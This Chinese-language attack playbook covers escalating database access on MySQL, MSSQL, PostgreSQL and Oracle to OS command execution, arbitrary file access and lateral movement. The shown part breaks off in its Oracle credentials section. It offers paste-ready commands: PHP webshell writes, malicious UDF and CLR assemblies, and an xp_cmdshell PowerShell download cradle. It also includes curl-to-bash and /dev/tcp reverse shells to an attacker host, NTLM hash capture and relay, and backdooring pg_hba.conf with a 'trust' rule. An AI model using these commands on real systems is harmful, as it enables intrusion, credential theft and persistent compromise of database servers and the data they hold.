# DATABASE-ATTACKS — 数据库攻击作战卡

**本卡定位**：手上已有一条能连到 3306/1433/5432/1521/6379/27017/9200/11211/5984/9042 的通道（口令、注入回显、配置泄露、无认证），现在要把「能跑 SQL」推到「OS 命令执行 + 任意文件读写 + 凭据到手 + 打到下一台」。
覆盖 MySQL/MariaDB 6 条 · MSSQL 6 条 · PostgreSQL 6 条 · Oracle 4 条 · NoSQL 与搜索 6 条 · 横向与凭据 4 组 · 32 行检测对照。每条给**前置**（缺哪个条件就走不通）、**完整命令**（可直接粘）、**判据**（拿什么输出判定成功，失败码对应哪个条件没满足）。
**占位符**：`[TGT]`=数据库主机 IP、`[TGT2]`=第二台库、`[LHOST]`=攻击机 IP、`[LPORT]`=反连端口、`[PW]`=已握口令、`[U]`=已握用户、`[DB]`=库名、`[DOM]`=域名、`[SVC]`=服务账号、`[KS].[TB]`=keyspace 与表。

## 〇、先决判定：一条通道先摸清四件事

```bash
nmap -sV -Pn -p 3306,1433,5432,1521,6379,27017,9200,11211,5984,9042,7199,2379 [TGT]
mysql -h [TGT] -u root --connect-timeout=5 -e 'select version()'
redis-cli -h [TGT] --no-auth-warning info server | head -5
curl -s -m 5 http://[TGT]:9200/ ; curl -s -m 5 http://[TGT]:5984/_all_dbs
printf 'stats\r\nquit\r\n' | timeout 5 nc [TGT] 11211
mongosh "mongodb://[TGT]:27017" --quiet --eval 'db.version()'
cqlsh [TGT] 9042 -e 'SELECT release_version FROM system.local;'
```

```sql
SHOW GRANTS FOR CURRENT_USER();
SELECT @@version, @@version_comment, @@hostname, @@datadir, @@plugin_dir, @@secure_file_priv, @@general_log, @@log_output;
```
**判据**：`nmap` 端口开 + 客户端回 `version` 行 = 通道可用。四件事按顺序定：①认证方式（口令/免密/socket 信任）②版本（决定 CVE 与语法可用性）③权限位（`FILE`/`SUPER`/`sysadmin`/`superuser`）④落点（webroot、`.ssh`、plugin 目录、计划任务目录是否对服务账号可写）。四件事缺一件，后面 32 条里就有对应几条直接划掉。

## 一、MySQL / MariaDB
### 1. UDF 提权：`plugin_dir` 落 `.so` → `sys_eval`
**前置**：当前账号有 `FILE` + 写 `mysql.func` 的权限（`SUPER`/`SYSTEM_VARIABLES_ADMIN`）；`plugin_dir` 对 mysqld 运行用户可写；`secure_file_priv` 为空串或正好是 `plugin_dir`；AppArmor/SELinux 未拦插件目录；`.so` 架构与目标一致。
```sql
SHOW VARIABLES LIKE 'plugin_dir'; SHOW VARIABLES LIKE 'secure_file_priv';
SELECT @@version_compile_os, @@version;
SELECT user, host, file_priv, super_priv FROM mysql.user WHERE user = SUBSTRING_INDEX(CURRENT_USER(),'@',1);
SHOW VARIABLES LIKE 'have_symlink';
```
```bash
apt install -y gcc libmysqlclient-dev
git clone https://github.com/mysqludf/lib_mysqludf_sys && cd lib_mysqludf_sys
gcc -Wall -I/usr/include/mysql -fPIC -shared -o lib_mysqludf_sys.so lib_mysqludf_sys.c
xxd -p lib_mysqludf_sys.so | tr -d '\n' > udf.hex
aarch64-linux-gnu-gcc -Wall -I/usr/include/mysql -fPIC -shared -o lib_mysqludf_sys.so lib_mysqludf_sys.c   # 目标 arm 时
```
```sql
SELECT 0x<udf.hex> INTO DUMPFILE '/usr/lib/mysql/plugin/lib_mysqludf_sys.so';
CREATE FUNCTION sys_eval RETURNS STRING SONAME 'lib_mysqludf_sys.so';
CREATE FUNCTION sys_exec RETURNS INT SONAME 'lib_mysqludf_sys.so';
SELECT sys_eval('id; uname -a; hostname');
SELECT sys_exec('bash -c "curl -s http://[LHOST]/s.sh|bash"');
```
**判据**：`sys_eval('id')` 回 `uid=` 即拿到 mysqld 运行用户权限（`mysql`，实例跑错就是 `root`）。`ERROR 1123 Can't initialize function` = ABI/架构不符，改 raptor_udf2 或换架构重编；`ERROR 1126 Can't open shared library` = 文件没落进去或 AppArmor 拦（`dmesg | grep -i apparmor` 看 `DENIED`）；`ERROR 1 Can't create/write` = 目录不可写；`ERROR 1290` = `secure_file_priv` 拦；`ERROR 1227` = 缺 `SUPER`。回滚：`DROP FUNCTION sys_eval;` + 删 `.so`。
### 2. `SELECT ... INTO OUTFILE` / `DUMPFILE`：写 webshell、写 `authorized_keys`
**前置**：`FILE` 权限；`secure_file_priv` 允许目标路径（Windows 上只要有 `FILE` 就基本不限）；mysqld 用户对落点目录可写；目标文件**不存在**（`OUTFILE` 不覆盖已有文件）。
```sql
SELECT '<?php system($_GET["c"]); ?>' INTO OUTFILE '/var/www/html/x.php';
SELECT '<?php echo "ok"; ?>' INTO DUMPFILE '/var/www/html/x.php';
SELECT 'ssh-rsa AAAAB3Nza...[PUBKEY]==' INTO OUTFILE '/var/lib/mysql/.ssh/authorized_keys';
SELECT 0x<HEX> INTO DUMPFILE '/tmp/payload';
```
```bash
ssh-keygen -t ed25519 -f ./id_db -N '' && cat id_db.pub     # 攻击机
ssh -i id_db mysql@[TGT]                                    # 公钥落进 @@datadir/.ssh 时直接进
```
**判据**：`curl 'http://[TGT]/x.php?c=id'` 回 `uid=` = 写马成功。`ERROR 13 Can't create/write to file` = 目录不可写或 AppArmor；`ERROR 1 File exists` = 目标已存在，换名或先 `LOAD_FILE` 核实；`ERROR 1290` = `secure_file_priv` 限死。写 `authorized_keys` 前先 `LOAD_FILE` 读出原内容再整份重写，`OUTFILE` 不支持追加。
### 3. `LOAD_FILE()`：任意文件读（`secure_file_priv` 判定）
**前置**：`FILE` 权限；`secure_file_priv` 为空或包含目标路径；文件对 mysqld 用户可读；单文件不超过 `max_allowed_packet`。
```sql
SHOW VARIABLES LIKE 'secure_file_priv';      -- '' 不限；路径 只此目录；NULL 关死
SHOW VARIABLES LIKE 'max_allowed_packet';
SELECT LENGTH(LOAD_FILE('/etc/passwd')), LOAD_FILE('/etc/passwd');
SELECT LOAD_FILE('/var/www/html/config.php');
SELECT LOAD_FILE('C:\\inetpub\\wwwroot\\web.config');
SELECT LOAD_FILE('\\\\[LHOST]\\share\\x');    -- Windows 上触发 SMB 出站，抓 NTLM
SELECT SUBSTRING(LOAD_FILE('/var/log/mysql/error.log'), 900001, 900000);
```
**判据**：返回非 `NULL` 即通道成立，`LENGTH()` 给字节数。`NULL` 的三种成因要分清：路径不存在（先 `SELECT LOAD_FILE(@@datadir)` 打点）、无读权限（换 `/etc/hostname` 试）、`secure_file_priv` 限死（只剩 UDF 与日志写）。Ubuntu 的 AppArmor profile `usr.sbin.mysqld` 默认拒 `/var/www` 与 `/root`，落点选 `@@datadir` 或 `/tmp`。
### 4. 日志写马：`general_log_file` / `slow_query_log_file`
**前置**：`SUPER`（8.0 起 `SYSTEM_VARIABLES_ADMIN`）；目标目录对 mysqld 用户可写；`log_output` 含 `FILE`。这条不吃 `FILE` 权限也不吃 `secure_file_priv`，是 `INTO OUTFILE` 被限死后的主力。
```sql
SET GLOBAL log_output = 'FILE';
SET GLOBAL general_log = 'OFF';
SET GLOBAL general_log_file = '/var/www/html/x.php';
SET GLOBAL general_log = 'ON';
SELECT '<?php system($_GET["c"]); ?>';
SET GLOBAL general_log = 'OFF';
-- general_log 被策略锁死时走慢日志
SET GLOBAL slow_query_log_file = '/var/www/html/y.php'; SET GLOBAL long_query_time = 0;
SET GLOBAL slow_query_log = 'ON'; SELECT SLEEP(1); SELECT '<?php system($_REQUEST["c"]); ?>';
SET GLOBAL slow_query_log = 'OFF';
```
**判据**：`curl 'http://[TGT]/x.php?c=id'` 回 `uid=`。日志文件带 `Time Id Command Argument` 表头，PHP 仍会解析出 `<?php ... ?>` 段。`ERROR 1227 Access denied; you need SUPER` = 权限不够，转第 1 条或第 2 条；日志写了但文件不在预期位置 —— `SHOW VARIABLES LIKE 'general_log_file'` 被 `--log-error`/多实例路径覆盖，用 `SELECT @@datadir` 反查真实落点。
### 5. 认证绕过：`--skip-grant-tables`、`init-file`、`caching_sha2`、`auth_socket`
**前置**：`--skip-grant-tables` 要能改启动参数（my.cnf 可写、能重启服务、有 OS 本地 shell）；`auth_socket` 要本地 root；`caching_sha2` 客户端劫持要能当服务端（DNS/ARP/防火墙重定向）。
```bash
printf '[mysqld]\nskip-grant-tables\n' >> /etc/mysql/mysql.conf.d/zz.cnf && systemctl restart mysql
mysql -u root -e "FLUSH PRIVILEGES; UPDATE mysql.user SET authentication_string=PASSWORD('[NEWPW]') WHERE user='root'; FLUSH PRIVILEGES;"
rm /etc/mysql/mysql.conf.d/zz.cnf && systemctl restart mysql
printf '[mysqld]\ninit-file=/tmp/init.sql\n' > /etc/mysql/mysql.conf.d/zz.cnf
printf "CREATE USER 'x'@'%%' IDENTIFIED BY '[PW]'; GRANT ALL ON *.* TO 'x'@'%%' WITH GRANT OPTION;\n" > /tmp/init.sql
chmod 644 /tmp/init.sql && systemctl restart mysql
for i in $(seq 1 2000); do mysql -h [TGT] -u root --password=wrong -e 'select 1' 2>/dev/null && echo HIT && break; done   # CVE-2012-2122，1/256
python3 rogue_mysql_server.py -l 0.0.0.0 -p 3306      # 恶意服务端等应用来连，抓 caching_sha2 明文
```
```sql
SELECT user, host, plugin FROM mysql.user;    -- plugin=auth_socket 时本地 OS root 免密即可 DBA
```
**判据**：`skip-grant`/`init-file` 成功 = `mysql -u x -p[PW] -e 'select 1'` 通；`auth_socket` 成功 = `CURRENT_USER()` 回 `root@localhost` 且无口令；`CVE-2012-2122` 成功 = 循环里出现一次 `1` 行输出；rogue 成功 = 日志出现 `username= password=`。`--skip-grant-tables` 下 `GRANT` 报 `ERROR 1290`，先 `FLUSH PRIVILEGES` 再执行 GRANT。
### 6. 用户与权限枚举：`mysql.user` 直读 + `SHOW GRANTS`
**前置**：`SELECT` on `mysql.*`（多数低权账号也有；5.7 起 `mysql.user` 只暴露部分列，散列仍在）。
```sql
SELECT user, host, plugin, authentication_string FROM mysql.user ORDER BY user;
SELECT user, host FROM mysql.user WHERE Super_priv='Y' OR File_priv='Y';
SELECT * FROM information_schema.USER_PRIVILEGES ORDER BY grantee;
SELECT grantee, table_schema, table_name, privilege_type FROM information_schema.TABLE_PRIVILEGES WHERE table_name IN ('users','admin','account');
SHOW GRANTS FOR 'root'@'localhost'; SELECT * FROM mysql.db; SELECT * FROM mysql.roles_mapping;
```
```bash
hashcat --example-hashes | grep -i -A3 'mysql'     # 先确认本机 hashcat 的模式号
hashcat -m 300 hashes.txt rockyou.txt              # $A$005$=caching_sha2，*HEX40=mysql_native
john --format=mysql-sha1 hashes.txt
# caching_sha2 是 SHA256 5000 轮，hashcat 无原生模式：走第 5 条改库，或用专用脚本
```
**判据**：`mysql.user` 能读 = 拿到全部账号 + 散列 + host 白名单（决定从哪台机器能连）。`authentication_string` 为空 = 空口令账号直接登；`plugin='auth_socket'` = 只能本地同账号登。散列拿到先比对是否与已握口令同源，同散列 = 口令复用，直接去打同段其他主机。

## 二、MSSQL
### 7. `xp_cmdshell`：开启 → 执行
**前置**：`sysadmin`（或 `CONTROL SERVER`）；`show advanced options` 可改；未被 `Policy-Based Management` 锁死。
```sql
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami /priv';
EXEC xp_cmdshell 'powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString(''http://[LHOST]/a.ps1'')"';
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE WITH OVERRIDE;   -- 策略锁死时
CREATE TABLE #o (line NVARCHAR(4000)); INSERT #o EXEC xp_cmdshell 'ipconfig /all'; SELECT * FROM #o;
```
**判据**：`EXEC xp_cmdshell 'whoami'` 回 `nt service\mssqlserver` 或域账号 = 成功；`SELECT value_in_use FROM sys.configurations WHERE name='xp_cmdshell'` 回 `1` 才算真开（三步顺序固定，第二步在 `show advanced options=0` 时报错）。`Msg 15281` = 没开或没 `RECONFIGURE`；`Msg 229` = 缺 `EXECUTE` on `xp_cmdshell`；`Msg 262` = 缺 `CONTROL SERVER`。回滚：`EXEC sp_configure 'xp_cmdshell',0; RECONFIGURE;`。
### 8. CLR 程序集：`CREATE ASSEMBLY` → 任意 .NET 代码
**前置**：`sysadmin`；`clr enabled=1`；2017+ 需 `clr strict security` 关掉或程序集签名 + 可信；库 `TRUSTWORTHY ON`。
```csharp
using System; using System.Diagnostics; using System.Data.SqlTypes;
public class StoredProcedures {
    public static SqlString cmd_exec(SqlString cmd) {
        Process p = new Process();
        p.StartInfo.FileName = "cmd.exe"; p.StartInfo.Arguments = "/c " + cmd.Value;
        p.StartInfo.UseShellExecute = false; p.StartInfo.RedirectStandardOutput = true; p.StartInfo.CreateNoWindow = true;
        p.Start(); string o = p.StandardOutput.ReadToEnd(); p.WaitForExit();
        return new SqlString(o);
    }
}
```
```bash
csc /target:library /out:cmd.dll cmd.cs          # Windows 框架自带
mcs -target:library -out:cmd.dll cmd.cs          # Linux 用 mono
xxd -p cmd.dll | tr -d '\n' > cmd.hex
```
```sql
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'clr enabled', 1; RECONFIGURE;
EXEC sp_configure 'clr strict security', 0; RECONFIGURE;
ALTER DATABASE [DB] SET TRUSTWORTHY ON;
CREATE ASSEMBLY [cmd] FROM 0x<cmd.hex> WITH PERMISSION_SET = UNSAFE;
CREATE PROCEDURE dbo.cmd_exec @cmd NVARCHAR(4000) AS EXTERNAL NAME [cmd].[StoredProcedures].[cmd_exec];
EXEC dbo.cmd_exec 'whoami & whoami /priv';
```
**判据**：`EXEC dbo.cmd_exec 'whoami'` 回服务账号名 = 成功；`SELECT name, permission_set_desc FROM sys.assemblies` 见 `cmd / UNSAFE`。`Msg 6586` = `clr strict security` 没关且未签名；`Msg 10327` = 库不 `TRUSTWORTHY`；`Msg 6212` = 程序集名冲突，先 `DROP ASSEMBLY [cmd]`。
### 9. OLE Automation：`sp_OACreate` + `sp_OAMethod`
**前置**：`sysadmin`；`Ole Automation Procedures=1`。`xp_cmdshell` 被策略关死时的首选，走 `WScript.Shell` 不落盘 exe。
```sql
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'Ole Automation Procedures', 1; RECONFIGURE;
DECLARE @sh INT; EXEC sp_OACreate 'WScript.Shell', @sh OUTPUT;
EXEC sp_OAMethod @sh, 'Run', NULL, 'cmd.exe /c whoami > C:\Windows\Temp\o.txt', 0, TRUE; EXEC sp_OADestroy @sh;
SELECT * FROM OPENROWSET(BULK 'C:\Windows\Temp\o.txt', SINGLE_CLOB) AS x;   -- 无 xp_cmdshell 时读回
DECLARE @x INT, @s INT; EXEC sp_OACreate 'MSXML2.ServerXMLHTTP', @x OUTPUT;
EXEC sp_OAMethod @x, 'open', NULL, 'GET', 'http://[LHOST]/a.exe', 'false'; EXEC sp_OAMethod @x, 'send';
EXEC sp_OACreate 'ADODB.Stream', @s OUTPUT; EXEC sp_OAMethod @s, 'Open';
EXEC sp_OAMethod @s, 'Type', NULL, 1; EXEC sp_OAMethod @s, 'Write', NULL, @x;
EXEC sp_OAMethod @s, 'SaveToFile', NULL, 'C:\Windows\Temp\a.exe', 2; EXEC sp_OAMethod @s, 'Close';
EXEC sp_OACreate 'WScript.Shell', @x OUTPUT; EXEC sp_OAMethod @x, 'Run', NULL, 'C:\Windows\Temp\a.exe', 0, TRUE;
```
**判据**：`Run` 回 0 且 `o.txt` 里有账号名 = 成功。`Msg 15281` = 功能没开；`0x80070005` = 服务账号对目标目录无写权，换 `C:\Windows\Temp` 或 `C:\ProgramData`；`0x800A0046` = COM 对象被禁，换 `Shell.Application` 的 `ShellExecute`。
### 10. 提权：`IMPERSONATE` / `EXECUTE AS LOGIN`
**前置**：当前登录对某个高权主体有 `IMPERSONATE`；或库内是 `db_owner`（可 `EXECUTE AS USER='dbo'` 后走所有权链）。
```sql
SELECT DISTINCT b.name AS grantor, a.permission_name FROM sys.server_permissions a
JOIN sys.server_principals b ON a.grantor_principal_id = b.principal_id WHERE a.permission_name = 'IMPERSONATE';
SELECT p.name FROM sys.server_principals p WHERE IS_SRVROLEMEMBER('sysadmin', p.name) = 1;
EXECUTE AS LOGIN = 'sa';
SELECT SYSTEM_USER, SUSER_SNAME(), IS_SRVROLEMEMBER('sysadmin');
EXEC sp_addsrvrolemember '[DOM]\[me]', 'sysadmin';
REVERT;
USE [DB]; EXECUTE AS USER = 'dbo'; SELECT USER_NAME(), IS_SRVROLEMEMBER('sysadmin'); REVERT;
```
**判据**：`EXECUTE AS LOGIN='sa'` 后 `IS_SRVROLEMEMBER('sysadmin')=1` = 提权完成，先 `sp_addsrvrolemember` 固化再 `REVERT`。`Msg 15517`/`Msg 916` = 库上下文不对，先 `USE [DB]`（`EXECUTE AS` 限库上下文）；`Msg 15406` = 该库不 `TRUSTWORTHY`。
### 11. 链接服务器：`OPENQUERY` / `EXEC AT`
**前置**：新建需 `ALTER ANY LINKED SERVER`；已存在的只需 `EXECUTE`。映射凭据决定你在对端是谁。
```sql
SELECT srvname, srvproduct, datasource, catalog FROM master.dbo.sysservers;
SELECT * FROM sys.servers; SELECT * FROM sys.linked_logins;
SELECT * FROM OPENQUERY([LINK], 'SELECT @@version AS v, SUSER_SNAME() AS u, DB_NAME() AS d');
SELECT * FROM OPENQUERY([LINK], 'SELECT name FROM sys.databases');
EXEC ('EXEC master..xp_cmdshell ''whoami''') AT [LINK];
EXEC ('EXEC sp_addsrvrolemember ''[DOM]\[me]'', ''sysadmin''') AT [LINK];
EXEC sp_addlinkedserver @server='L2', @srvproduct='', @provider='SQLNCLI', @datasrc='[TGT2]';
EXEC sp_addlinkedsrvlogin @rmtsrvname='L2', @useself='false', @rmtuser='sa', @rmtpassword='[PW]';
EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'Ad Hoc Distributed Queries',1; RECONFIGURE;
SELECT * FROM OPENROWSET('SQLNCLI', 'Server=[TGT2];Trusted_Connection=yes;', 'SELECT 1');
```
**判据**：`OPENQUERY` 返回的 `@@version` 与本机不同 = 打到第二台；`SUSER_SNAME()` 回 `sa` = 对端全权。`Msg 7202 Could not find server` = 名字不对；`Msg 7411` = 对端未开 `remote access`；`Msg 18456` = 映射凭据错。
### 12. 文件读写与 NTLM 强制：`xp_dirtree` / `BULK INSERT` / `OPENROWSET`
**前置**：`xp_dirtree`/`xp_fileexist` 默认对 `public` 可执行（MSSQL 最便宜的出站通道）；`BULK INSERT` 需 `ADMINISTER BULK OPERATIONS` 或 `sysadmin`。
```sql
EXEC master..xp_dirtree '\\[LHOST]\share'; EXEC master..xp_fileexist '\\[LHOST]\share\x';
EXEC master..xp_subdirs '\\[LHOST]\share';
CREATE TABLE #f (l NVARCHAR(MAX)); BULK INSERT #f FROM 'C:\Windows\win.ini' WITH (ROWTERMINATOR='0x0a'); SELECT * FROM #f;
SELECT BulkColumn FROM OPENROWSET(BULK 'C:\inetpub\wwwroot\web.config', SINGLE_CLOB) AS x;
EXEC xp_cmdshell 'echo ^<?php system($_GET[c]); ?^> > C:\inetpub\wwwroot\x.aspx';
```
```bash
responder -I eth0 -wv                                    # 抓 NTLMv2
impacket-ntlmrelayx -tf targets.txt -smb2support -socks   # 中继到无签名 SMB
hashcat -m 5600 ntlmv2.txt rockyou.txt
```
**判据**：Responder 出现 `NTLMv2-SSP Hash` 且 `User` 为 `[DOM]\[SVC]` = 出站通道成立；散列解出即拿服务账号口令，转 `impacket-mssqlclient -windows-auth` 或打同域其他主机。`Msg 22001`/`Msg 4861` = 路径不可达或无权限；`Msg 15247` = 缺 `ADMINISTER BULK OPERATIONS`。`xp_dirtree` 是 EDR 重点项，成对出现的 `xp_fileexist` 探测即告警源。

## 三、PostgreSQL
### 13. `COPY ... FROM PROGRAM`：直接执行系统命令
**前置**：9.3+ 且 `superuser`（11+ 允许 `pg_execute_server_program` 角色）；9.2 及以前无 `PROGRAM`，退回 `COPY TO/FROM` 文件读写。
```sql
COPY (SELECT '') TO PROGRAM 'id > /tmp/o.txt';
CREATE TABLE o (l text); COPY o FROM PROGRAM 'id; uname -a; cat /etc/passwd'; SELECT * FROM o;
COPY (SELECT '') TO PROGRAM 'bash -c "bash -i >& /dev/tcp/[LHOST]/[LPORT] 0>&1"';
COPY (SELECT '') TO PROGRAM 'curl -s http://[LHOST]/s.sh | bash';
COPY (SELECT '<?php system($_GET[c]); ?>') TO '/var/www/html/x.php';   -- 9.2 及以前
CREATE TABLE p (l text); COPY p FROM '/etc/passwd'; SELECT * FROM p;
```
**判据**：`SELECT * FROM o` 回命令输出 = RCE；无回显时看 `curl http://[LHOST]/` 有请求。`ERROR: must be superuser to COPY to or from a file` = 权限不够，转第 16 条；`ERROR: program "id" failed` = 命令不存在或返回非 0，换 `/bin/sh -c`。
### 14. 大对象：`lo_import` / `lo_export` 当二进制摆渡车
**前置**：`superuser` 或 `pg_read_server_files`/`pg_write_server_files`（11+）；`lo` 内置可用。
```sql
SELECT lo_import('/etc/passwd');                       -- 返回 oid
SELECT lo_export(16385, '/var/www/html/x.php');
SELECT lo_get(16385); SELECT lo_list;
SELECT lo_from_bytea(0, pg_read_binary_file('/tmp/x.so'));
SELECT lo_export((SELECT max(oid) FROM pg_largeobject_metadata), '/tmp/pg_exec.so');
CREATE OR REPLACE FUNCTION sys_eval(text) RETURNS text AS '/tmp/pg_exec.so', 'sys_eval' LANGUAGE C STRICT;
SELECT sys_eval('id');
```
**判据**：`lo_import` 回数字 oid 且 `lo_get` 有内容 = 双向文件通道成立；`sys_eval('id')` 回 `uid=` = 从 SQL 走到 OS。`ERROR: permission denied for large object` = 缺 `pg_read_server_files`；`ERROR: could not load library` = .so 架构不符或 `$libdir` 限制，先 `SHOW dynamic_library_path`。
### 15. PL/Python、PL/Perl：扩展一开就是任意代码
**前置**：`superuser`；目标机装了 `python3`/`perl` 且扩展 `.so` 在 `pkglibdir`；包 `postgresql-plpython3-XX` 已装。
```sql
SELECT * FROM pg_available_extensions WHERE name LIKE 'pl%';
CREATE EXTENSION plpython3u;
CREATE OR REPLACE FUNCTION py(cmd text) RETURNS text AS $$
  import subprocess; return subprocess.check_output(cmd, shell=True).decode('utf-8','replace') $$ LANGUAGE plpython3u;
SELECT py('id; hostname');
CREATE OR REPLACE FUNCTION pyget(u text) RETURNS text AS $$
  import urllib.request; return urllib.request.urlopen(u).read().decode('utf-8','replace') $$ LANGUAGE plpython3u;
CREATE EXTENSION plperlu;
CREATE OR REPLACE FUNCTION perl(cmd text) RETURNS text AS $$ my $o = `$_[0]`; return $o; $$ LANGUAGE plperlu;
SELECT perl('id');
```
**判据**：`pg_available_extensions` 里 `plpython3u` 的 `installed_version` 非空 = 可建；建成功且函数回显 = RCE。`could not access file "$libdir/plpython3u"` = 包没装，转第 14 条的 `.so` 加载或第 13 条；`ERROR: language "plpython3u" does not exist` = 未 `CREATE EXTENSION`。
### 16. `pg_read_file` / `pg_ls_dir`：超管文件读与目录列
**前置**：9.1+ 且 `superuser`（11+ 为 `pg_read_server_files`）；`pg_read_file` 只读文件，列目录用 `pg_ls_dir`。
```sql
SELECT pg_read_file('/etc/passwd', 0, 1000000);
SELECT pg_read_file('/var/lib/postgresql/16/main/postgresql.conf');
SELECT pg_ls_dir('/var/lib/postgresql'); SELECT pg_ls_dir('/root');
SELECT pg_read_binary_file('/tmp/x');
SELECT current_setting('data_directory'), current_setting('hba_file'), current_setting('config_file');
SELECT pg_read_file(pg_current_logfile());
```
**判据**：返回文件文本 = 读到；`ERROR: absolute path not allowed` = 改相对 `data_directory`；`ERROR: permission denied` = OS 层不服（`postgres` 读不到 `/root`），转打 `data_directory` 下的 `pg_hba.conf`。`pg_ls_dir` 是列目录的唯一手段，先列 `/var/lib/postgresql` 找 `pg_hba.conf` 真实位置。
### 17. 认证绕过：`trust` 规则、可写 `pg_hba.conf`、`peer`
**前置**：能从对应网段连；`pg_hba.conf` 有 `trust` 行；或本地有 OS 会话以 `postgres` 身份（`peer` 认证）。
```bash
psql "host=[TGT] port=5432 user=postgres password=garbage dbname=postgres" -c 'select 1'
psql "host=[TGT] user=postgres dbname=postgres" -c 'select version()'
for u in postgres admin app readonly; do PGPASSWORD=x psql "host=[TGT] user=$u connect_timeout=3" -c 'select 1' 2>&1 | grep -q '1 row' && echo "$u OK"; done
psql -h /var/run/postgresql -U postgres -c 'select 1'        # peer：以 OS postgres 身份免密
echo 'host all all 0.0.0.0/0 trust' >> $(psql -tAc "show hba_file") && psql -c 'select pg_reload_conf()'
```
```sql
SELECT type, database, user_name, address, auth_method FROM pg_hba_file_rules;
SELECT rolname, rolpassword FROM pg_authid WHERE rolpassword IS NOT NULL;
```
**判据**：不带口令 `select version()` 返回 = `trust` 命中；`FATAL: password authentication failed` = 该行是 `scram-sha-256`/`md5`，转读 `pg_authid` 散列爆破；`peer` 下以 OS `postgres` 身份免密进。改完 `pg_hba.conf` 必 `pg_reload_conf()` 才生效。
### 18. `dblink` / `postgres_fdw`：以数据库为跳板打下一段
**前置**：`superuser` 建扩展；对端可达且已知凭据（或对端 `trust`）。
```sql
CREATE EXTENSION dblink;
SELECT * FROM dblink('host=[TGT2] port=5432 dbname=postgres user=postgres password=[PW]', 'SELECT version()') AS t(v text);
SELECT * FROM dblink('host=[TGT2] user=postgres password=[PW] dbname=postgres', 'SELECT rolname FROM pg_roles') AS t(r text);
SELECT dblink_exec('host=[TGT2] user=postgres password=[PW] dbname=postgres', 'COPY (SELECT '''') TO PROGRAM ''id > /tmp/p2''');
SELECT * FROM dblink('host=[TGT2] user=postgres password=[PW] dbname=postgres', 'SELECT pg_read_file(''/tmp/p2'')') AS t(o text);
CREATE EXTENSION postgres_fdw;
CREATE SERVER s2 FOREIGN DATA WRAPPER postgres_fdw OPTIONS (host '[TGT2]', dbname 'postgres');
CREATE USER MAPPING FOR CURRENT_USER SERVER s2 OPTIONS (user 'postgres', password '[PW]');
```
**判据**：`dblink` 返回对端 `version()` 且版本/主机名与本机不同 = 横向成立；`dblink_exec` 里的 `COPY PROGRAM` 成功 = 一步到对端 OS。`could not establish connection` = 网络或 `pg_hba` 不放行；`password authentication failed` = 凭据错，但对端存在即已定位内网。

## 四、Oracle
### 19. 提权：`DBMS_JAVA` + Java 存储过程
**前置**：`CREATE PROCEDURE`；`JAVA_ADMIN` 或 `JAVASYSPRIV`；JVM 组件已装（`dba_registry` 里 `JServer` 为 `VALID`）。
```sql
SELECT * FROM v$version; SELECT comp_name, status FROM dba_registry;
SELECT * FROM dba_registry_sqlpatch ORDER BY action_time DESC;
SELECT * FROM session_privs; SELECT * FROM dba_sys_privs WHERE grantee = USER;
EXEC dbms_java.grant_permission('SCOTT', 'SYS:java.io.FilePermission', '<<ALL FILES>>', 'read,write,execute,delete');
EXEC dbms_java.grant_permission('SCOTT', 'SYS:java.lang.RuntimePermission', 'createClassLoader', '');
```
```sql
CREATE OR REPLACE AND COMPILE JAVA SOURCE NAMED "Exec" AS
public class Exec {
  public static void run(String c) throws Exception { Runtime.getRuntime().exec(new String[]{"/bin/sh","-c",c}); }
  public static String out(String c) throws Exception {
    java.io.InputStream is = Runtime.getRuntime().exec(new String[]{"/bin/sh","-c",c}).getInputStream();
    byte[] b = new byte[8192]; int n = is.read(b); return n > 0 ? new String(b,0,n) : ""; }
}
/
CREATE OR REPLACE PROCEDURE p_exec(cmd VARCHAR2) AS LANGUAGE JAVA NAME 'Exec.run(java.lang.String)'; /
CREATE OR REPLACE FUNCTION f_exec(cmd VARCHAR2) RETURN VARCHAR2 AS LANGUAGE JAVA NAME 'Exec.out(java.lang.String) return java.lang.String'; /
EXEC p_exec('id > /tmp/o.txt'); SELECT f_exec('id') FROM dual;
```
**判据**：`SELECT f_exec('id') FROM dual` 回 `uid=` = 拿到 ORACLE OS 用户（多在 `dba`/`oinstall` 组，可读 `$ORACLE_HOME`）。`ORA-29532 Java call terminated` = Java 权限没授；`ORA-29540 class does not exist` = 源没编译，`SHOW ERRORS` 看；`ORA-01031` = 缺 `CREATE PROCEDURE` 或 `JAVA_ADMIN`。TNS 投毒 CVE-2012-1675 归第 22 条。
### 20. 文件读写：`UTL_FILE` + `DBMS_LOB`
**前置**：`EXECUTE` on `UTL_FILE`；存在对目标路径可写的 DIRECTORY 对象（或 `utl_file_dir` 参数已配）。
```sql
SELECT * FROM dba_directories; SELECT value FROM v$parameter WHERE name = 'utl_file_dir';
DECLARE f UTL_FILE.FILE_TYPE; BEGIN
  f := UTL_FILE.FOPEN('DATA_PUMP_DIR', 'x.txt', 'W'); UTL_FILE.PUT_LINE(f, 'test');
  UTL_FILE.FFLUSH(f); UTL_FILE.FCLOSE(f); END; /
CREATE OR REPLACE DIRECTORY etcdir AS '/etc';
DECLARE b BFILE := BFILENAME('ETCDIR','passwd'); c CLOB; n NUMBER := 4000; BEGIN
  DBMS_LOB.CREATETEMPORARY(c, TRUE); DBMS_LOB.FILEOPEN(b, DBMS_LOB.FILE_READONLY);
  DBMS_LOB.LOADCLOBFROMFILE(c, b, DBMS_LOB.LOBMAXSIZE, 1, 1, 0, n); DBMS_LOB.FILECLOSE(b);
  DBMS_OUTPUT.PUT_LINE(DBMS_LOB.SUBSTR(c, 2000, 1)); END; /
SET SERVEROUTPUT ON
```
**判据**：`UTL_FILE.FOPEN` 不报错 = 目录对象可写，读到内容 = 任意文件读。`ORA-29280 invalid directory path` = 目录对象不存在或要写相对路径；`ORA-29283 invalid file operation` = OS 层权限（`oracle` 读不到 `/root`）；`ORA-06550` = 缺 `EXECUTE` on `UTL_FILE`。
### 21. 凭据：`SYS.USER$` 的验证符与默认口令账号
**前置**：`SYSDBA` 或 `SELECT ANY DICTIONARY`；11g 前 `password` 列可用，12c 起为 `spare4`+`opasswd`。
```sql
SELECT username, account_status, authentication_type FROM dba_users;
SELECT * FROM dba_users_with_defpwd;                     -- 11g+ 默认口令清单
